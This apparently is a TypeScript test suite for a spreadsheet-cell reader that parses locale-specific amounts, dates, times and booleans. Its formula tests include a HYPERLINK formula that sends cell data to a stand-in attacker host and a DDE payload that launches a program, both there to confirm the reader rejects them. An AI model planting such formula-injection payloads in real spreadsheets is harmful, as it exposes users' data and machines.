/** What a cell says: amounts, days, yes and no, in the ways in which countries and programs write them. */
import { describe, expect, test } from 'bun:test'
import type { DataSchema } from '../../../schema/data.ts'
import { guessWriting } from '../../index.ts'
import { plainDay, plainNumber, readCell } from '../read-cell.ts'

const DE = { decimal: ',', days: 'dmy' } as const
const US = { decimal: '.', days: 'mdy' } as const
const AMOUNT: DataSchema = { type: 'string', format: 'decimal', currency: 'EUR' }
const value = (cell: Parameters<typeof readCell>[0], schema: DataSchema, writing: Parameters<typeof readCell>[2] = DE) => {
  const read = readCell(cell, schema, writing)
  return 'value' in read ? read.value : `${read.code}: ${read.message}`
}

describe('amounts', () => {
  test.each([
    ['1.234,56', '1234.56'], ['1234,5', '1234.5'], ['0,05', '0.05'], ['1.234', '1234'], ['1.234.567,00', '1234567.00'], ["1'234,50", '1234.50'], ['1 234,50', '1234.50'], ['1\u202f234,50', '1234.50'], ['-12,00', '-12.00'],
    ['12,00-', '-12.00'], ['(12,00)', '-12.00'], ['−7', '-7'], ['+7', '7'], ['007', '7'], ['12.34', null], ['1.23,4', null], ['1.234.56', null], ["1.234'567", null], ['1,234,567', null], ['12,', null], ['', null], ['(-5)', null], ['1e5', null], ['12 a', null],
  ])('%s with a comma', (text, expected) => expect(plainNumber(text, DE)).toBe(expected))
  test.each([['1,234.56', '1234.56'], ['1234.5', '1234.5'], ['1.234', '1.234'], ['1,234', '1234'], ['1.234,56', null], ['12,34', null]])('%s with a dot', (text, expected) => expect(plainNumber(text, US)).toBe(expected))

  test('with a currency: the one of the field, none, and another one', () => {
    for (const text of ['1.234,56 €', '€ 1.234,56', 'EUR 1.234,56', '1.234,56 EUR', ' 1.234,56 ']) expect(value(text, AMOUNT)).toBe('1234.56')
    expect(value('-€5,00', AMOUNT)).toBe('-5.00')
    expect(value('CHF 12,00', AMOUNT)).toBe('not_readable: "CHF 12,00" is in CHF, and this field is in EUR.')
    expect(value('12,00 £', AMOUNT)).toBe('not_readable: "12,00 £" is in £, and this field is in EUR.')
    // many countries have a dollar, and those with the euro have none
    expect(value('$ 1.234,56', AMOUNT)).toBe('not_readable: "$ 1.234,56" is in $, and this field is in EUR.')
    for (const currency of ['USD', 'AUD', undefined]) expect(value('$ 1.234,56', { type: 'string', format: 'decimal', ...(currency && { currency }) })).toBe('1234.56')
    expect(value('viel', AMOUNT)).toBe('not_readable: "viel" is no amount in the form 1.234,56.')
  })

  test('signs that nobody sees are no part of a number, a day or a word of a list, and a free text keeps them', () => {
    expect(value('\ufeff1.234,56\u200b', AMOUNT)).toBe('1234.56')
    expect(value('31.\u00a012.\u00a02026\u200e', { type: 'string', format: 'date' })).toBe('2026-12-31')
    expect(value('zurück\u200b'.normalize('NFD'), { type: 'string', enum: ['Zurück'] })).toBe('Zurück')
    expect(value('ja\u200b', { type: 'boolean' })).toBe(true)
    // what the business system wrote is the case that is tested
    expect(value('DE\u200b', { type: 'string' })).toBe('DE\u200b')
    expect(value('["a\u00a0b"]', { type: 'array', items: { type: 'string' } })).toEqual(['a\u00a0b'])
  })

  test('a number of a JSON file, and one whose digits are lost', () => {
    expect([value(120.5, AMOUNT), value(7, AMOUNT)]).toEqual(['120.5', '7'])
    expect(value(12345678901234567890, AMOUNT)).toStartWith('not_readable: This number is too long')
    expect(value(1e-9, AMOUNT)).toStartWith('not_readable: 1e-9 is no amount')
  })
})

// each country as its own programs write it: the signs of the currency, the thousands, the brackets of an accountant, the day and the time
const COUNTRIES = [
  ['en-US', 'USD'], ['en-GB', 'GBP'], ['de-DE', 'EUR'], ['de-CH', 'CHF'], ['fr-FR', 'EUR'], ['es-ES', 'EUR'], ['es-MX', 'MXN'], ['it-IT', 'EUR'], ['nl-NL', 'EUR'], ['pt-BR', 'BRL'], ['pt-PT', 'EUR'], ['pl-PL', 'PLN'],
  ['cs-CZ', 'CZK'], ['sk-SK', 'EUR'], ['sv-SE', 'SEK'], ['da-DK', 'DKK'], ['nb-NO', 'NOK'], ['hu-HU', 'HUF'], ['ro-RO', 'RON'], ['bg-BG', 'BGN'], ['hr-HR', 'EUR'], ['tr-TR', 'TRY'], ['uk-UA', 'UAH'], ['he-IL', 'ILS'],
  ['ja-JP', 'JPY'], ['zh-CN', 'CNY'], ['ko-KR', 'KRW'], ['en-IN', 'INR'], ['id-ID', 'IDR'], ['vi-VN', 'VND'], ['en-AU', 'AUD'], ['en-CA', 'CAD'], ['fr-CA', 'CAD'], ['en-ZA', 'ZAR'], ['en-NG', 'NGN'],
] as const
describe('as a country writes it', () => {
  test.each(COUNTRIES)('%s: amounts in %s', (country, currency) => {
    const decimal = new Intl.NumberFormat(country).formatToParts(1.5).find(({ type }) => type === 'decimal')!.value as '.' | ','
    const amounts = [0, 5, -5, 12.5, 999.99, 1234.56, -1234.56, 123456.78, 1234567.89, -12345678.9, 1000, 100000]
    for (const style of [{}, { currencyDisplay: 'code' }, { currencySign: 'accounting' }] as const) {
      const format = new Intl.NumberFormat(country, { style: 'currency', currency, ...style })
      const digits = format.resolvedOptions().maximumFractionDigits ?? 2
      const cells = amounts.map((amount) => format.format(amount))
      const field = { ...AMOUNT, currency }
      expect(cells.map((cell) => Number(value(cell, field, { decimal, days: 'dmy' })) + 0)).toEqual(amounts.map((amount) => Number(Number(format.formatToParts(amount).filter(({ type }) => type === 'integer' || type === 'fraction').map(({ type, value: part }) => (type === 'fraction' ? `.${part}` : part)).join('')) * (amount < 0 ? -1 : 1))))
      expect(digits > 0 ? guessWriting(cells) : { decimal, isSure: { decimal: true } }).toMatchObject({ decimal, isSure: { decimal: true } })
    }
  })

  test.each(COUNTRIES)('%s: days and moments', (country) => {
    const days = ['2026-12-31', '2026-02-01', '2026-03-13', '2027-11-05', '2026-10-28']
    const [day, moment] = [new Intl.DateTimeFormat(country, { dateStyle: 'short', timeZone: 'UTC' }), new Intl.DateTimeFormat(country, { dateStyle: 'short', timeStyle: 'short', timeZone: 'UTC' })]
    const guess = guessWriting(days.map((one) => day.format(new Date(one))))
    expect(guess.isSure.days).toBe(true)
    expect(days.map((one) => value(day.format(new Date(one)), { type: 'string', format: 'date' }, guess))).toEqual(days)
    // the hour before the day, with an "h" between, and a word for the half of the day that is not English
    if (['vi-VN', 'fr-CA', 'ko-KR'].includes(country)) return
    for (const time of ['T00:05:00Z', 'T09:30:00Z', 'T12:15:00Z', 'T23:59:00Z']) expect(days.map((one) => value(moment.format(new Date(one + time)), { type: 'string', format: 'date-time' }, guess))).toEqual(days.map((one) => one + time))
  })
})

test('what stands beside an amount', () => {
  const inCurrency = (text: string, currency: string, writing: Parameters<typeof value>[2] = US) => value(text, { ...AMOUNT, currency }, writing)
  expect([inCurrency('¥1,200', 'CNY'), inCurrency('¥1,200', 'JPY'), inCurrency('¥1,200', 'EUR')]).toEqual(['1200', '1200', 'not_readable: "¥1,200" is in JPY or CNY, and this field is in EUR.'])
  expect([inCurrency('$1,234.56 USD', 'USD'), inCurrency('$5.00 CAD', 'USD'), inCurrency('US$ 5.00', 'USD')]).toEqual(['1234.56', 'not_readable: "$5.00 CAD" is in CAD, and this field is in USD.', '5.00'])
  // two that contradict each other, and letters that are no currency
  expect(['€5.00 USD', '5.00 pcs', 'about 5.00', '5.00 €€', '€', '€ €'].map((text) => inCurrency(text, 'EUR'))).toEqual(['€5.00 USD', '5.00 pcs', 'about 5.00', '5.00 €€', '€', '€ €'].map((text) => `not_readable: "${text}" is no amount in the form 1,234.56.`))
  expect([inCurrency('($5.00)', 'USD'), inCurrency('5.00- $', 'USD'), inCurrency('$(5.00)', 'USD'), inCurrency('-Rs. 12,34,567.00', 'INR')]).toEqual(['-5.00', '-5.00', '-5.00', '-1234567.00'])
  expect(['12,34,567', '1,23,456.7', '12,34,56', '123,45,678', '12,345,67', '1,2,345'].map((text) => plainNumber(text, US))).toEqual(['1234567', '123456.7', null, null, null, null])
})

describe('days', () => {
  test.each([['31.12.2026', '2026-12-31'], ['1.2.2026', '2026-02-01'], ['01/02/26', '2026-02-01'], ['2026-02-01', '2026-02-01'], ['01.02.2026 14:30', '2026-02-01'], ['29.02.2027', null], ['12.31.2026', null], ['2026', null], ['1.2', null], ['01.02.026', null]])('%s, the day first', (text, expected) => expect(plainDay(text, DE)).toBe(expected))
  test.each([['12/31/2026', '2026-12-31'], ['2/1/2026', '2026-02-01'], ['31/12/2026', null]])('%s, the month first', (text, expected) => expect(plainDay(text, US)).toBe(expected))
  test('a moment, with a zone and without one', () => {
    const MOMENT: DataSchema = { type: 'string', format: 'date-time' }
    expect([value('01.02.2026 9:05', MOMENT), value('2026-02-01T09:05:07+0100', MOMENT), value('01.02.2026 25:00', MOMENT)]).toEqual(['2026-02-01T09:05:00Z', '2026-02-01T09:05:07+01:00', 'not_readable: "01.02.2026 25:00" is no moment in the form 31.12.2026 14:30.'])
  })

  test('a moment as databases and programs print it', () => {
    const MOMENT: DataSchema = { type: 'string', format: 'date-time' }
    const said = (text: string, days: 'ymd' | 'dmy' | 'mdy' = 'ymd') => value(text, MOMENT, { decimal: '.', days })
    expect(['2026-12-31 14:30:00.123456+01', '2026-12-31 14:30:00+00', '2026-12-31 14:30:00 -0530', '2026-12-31 14:30:00.0000000 +05:30', '2026-12-31 14:30:05 UTC'].map((text) => said(text)))
      .toEqual(['2026-12-31T14:30:00+01:00', '2026-12-31T14:30:00+00:00', '2026-12-31T14:30:00-05:30', '2026-12-31T14:30:00+05:30', '2026-12-31T14:30:05Z'])
    expect(['12/31/2026 12:00:00 AM', '12/31/2026 12:00 pm', '12/31/2026, 2:05 p.m.'].map((text) => said(text, 'mdy'))).toEqual(['2026-12-31T00:00:00Z', '2026-12-31T12:00:00Z', '2026-12-31T14:05:00Z'])
    expect(said('31.12.2026, 14.30 Uhr', 'dmy')).toBe('2026-12-31T14:30:00Z')
    // browsers and programs write it so since the tables of countries of 2026 (ICU 79)
    expect([said('31.12.26 г., 14:30 ч.', 'dmy'), said('31.12.2026 г., 14:30:05 ч', 'dmy'), said('31.12.26 г., 14:30', 'dmy')]).toEqual(['2026-12-31T14:30:00Z', '2026-12-31T14:30:05Z', '2026-12-31T14:30:00Z'])
    for (const text of ['2026-12-31 14:30 PM', '2026-12-31 24:00', '2026-12-31 14:60', '2026-12-31 14:30:60', '2026-12-31 14:30 later', '2026-12-31', '2026-12-31 14']) expect(said(text)).toStartWith('not_readable')
  })
})

test('yes and no, whole numbers, one of a few words, and an empty cell', () => {
  const YES: DataSchema = { type: 'boolean' }
  expect(['Ja', 'nein', 'TRUE', '0', 'x', 1].map((cell) => value(cell, YES))).toEqual([true, false, true, false, true, true])
  expect(value('vielleicht', YES)).toBe('not_readable: "vielleicht" is neither yes nor no.')
  expect([value('1.200', { type: 'integer' }), value('12,0', { type: 'integer' }), value('12,5', { type: 'integer' })]).toEqual([1200, 12, 'not_readable: "12,5" is no whole number.'])
  const STATUS: DataSchema = { type: 'string', enum: ['open', 'paid'] }
  expect([value(' Paid ', STATUS), value('bezahlt', STATUS)]).toEqual(['paid', 'not_readable: "bezahlt" is none of: open, paid. Say what it means.'])
  expect([value('  ', STATUS), value(null, YES), value(undefined, YES)]).toEqual([undefined, undefined, undefined])
  expect(value('  two blanks stay  ', { type: 'string' })).toBe('  two blanks stay')
})

describe('formulas are never worked out, and never kept as a value', () => {
  const TEXT: DataSchema = { type: 'string' }
  test.each(['=A1*2', ' =SUM(B2:B9)', '=HYPERLINK("https://evil.example/?x="&A1,"open")', '@SUM(1)', "+cmd|' /C calc'!A0", '-SUM(A1)'])('%s', (cell) => {
    for (const schema of [TEXT, AMOUNT]) expect(value(cell, schema)).toBe('formula: This cell holds a formula and not its value. Save the table with its values.')
  })
  test.each(['#N/A', '#NV', '#REF!', '#DIV/0!', '#WERT!'])('%s', (cell) => expect(value(cell, TEXT)).toBe(`formula: This cell holds ${cell}, an error of a spreadsheet.`))
  test('what only looks like one', () => {
    for (const cell of ['+49 170 1234567', '- the lamp is broken', '@mia please look', '-12', '#4711', 'a = b']) expect(value(cell, TEXT)).toBe(cell)
    expect(value('="00123"', TEXT)).toBe('00123')
  })
})

test('how a file writes numbers and days is proposed, and it says when no value tells', () => {
  expect(guessWriting(['1.234,56', '7,00', '31.12.2026', 'text'])).toEqual({ decimal: ',', days: 'dmy', isSure: { decimal: true, days: true } })
  expect(guessWriting(['1,234.56', '12/31/2026'])).toEqual({ decimal: '.', days: 'mdy', isSure: { decimal: true, days: true } })
  expect(guessWriting(['1.234,56\u200b', '31.\u00a012.\u00a02026\ufeff'])).toEqual({ decimal: ',', days: 'dmy', isSure: { decimal: true, days: true } })
  // the year stands behind, so it is not proposed that it stands in front
  expect(guessWriting(['1.234', '03/04/2026'])).toEqual({ decimal: '.', days: 'dmy', isSure: { decimal: false, days: false } })
  // nobody writes the month first and points behind it
  expect(guessWriting(['01.02.2027', '3. 4. 2027'])).toEqual({ decimal: '.', days: 'dmy', isSure: { decimal: false, days: true } })
  expect(guessWriting(['01.02.2027', '12/31/2026']).isSure.days).toBe(false)
  expect(guessWriting(['7,50', '7.50']).isSure.decimal).toBe(false)
  expect(guessWriting([12, null, undefined, '2026-01-02'])).toMatchObject({ days: 'ymd', isSure: { days: true } })
  expect(guessWriting(['(7,50)', '(7,50 €)'])).toMatchObject({ decimal: ',', isSure: { decimal: true } })
})

test('a year with two digits stands where fewer different numbers are', () => {
  const days = (...cells: string[]) => { const guess = guessWriting(cells); return [guess.days, guess.isSure.days] }
  expect(days('26/12/31', '26/12/28', '26/11/05')).toEqual(['ymd', true])
  expect(days('31/12/26', '28/12/26', '05/11/26')).toEqual(['dmy', true])
  expect(days('12/31/26', '12/28/26', '11/05/26')).toEqual(['mdy', true])
  expect(days('12/11/99', '15/11/99')).toEqual(['dmy', true])
  expect(days('99/11/12')).toEqual(['ymd', true])
  // it can be both, and a person has to say it
  expect(days('26/12/31')).toEqual(['dmy', false])
  expect(days('26/12/31', '27/11/30')).toEqual(['dmy', false])
  expect(days('26/12/31', '2026-12-31')[1]).toBe(false)
  // the numbers of versions beside real days
  expect(days('10.1.2', '10.1.3', '10.1.4', '31.12.2026')).toEqual(['dmy', true])
})
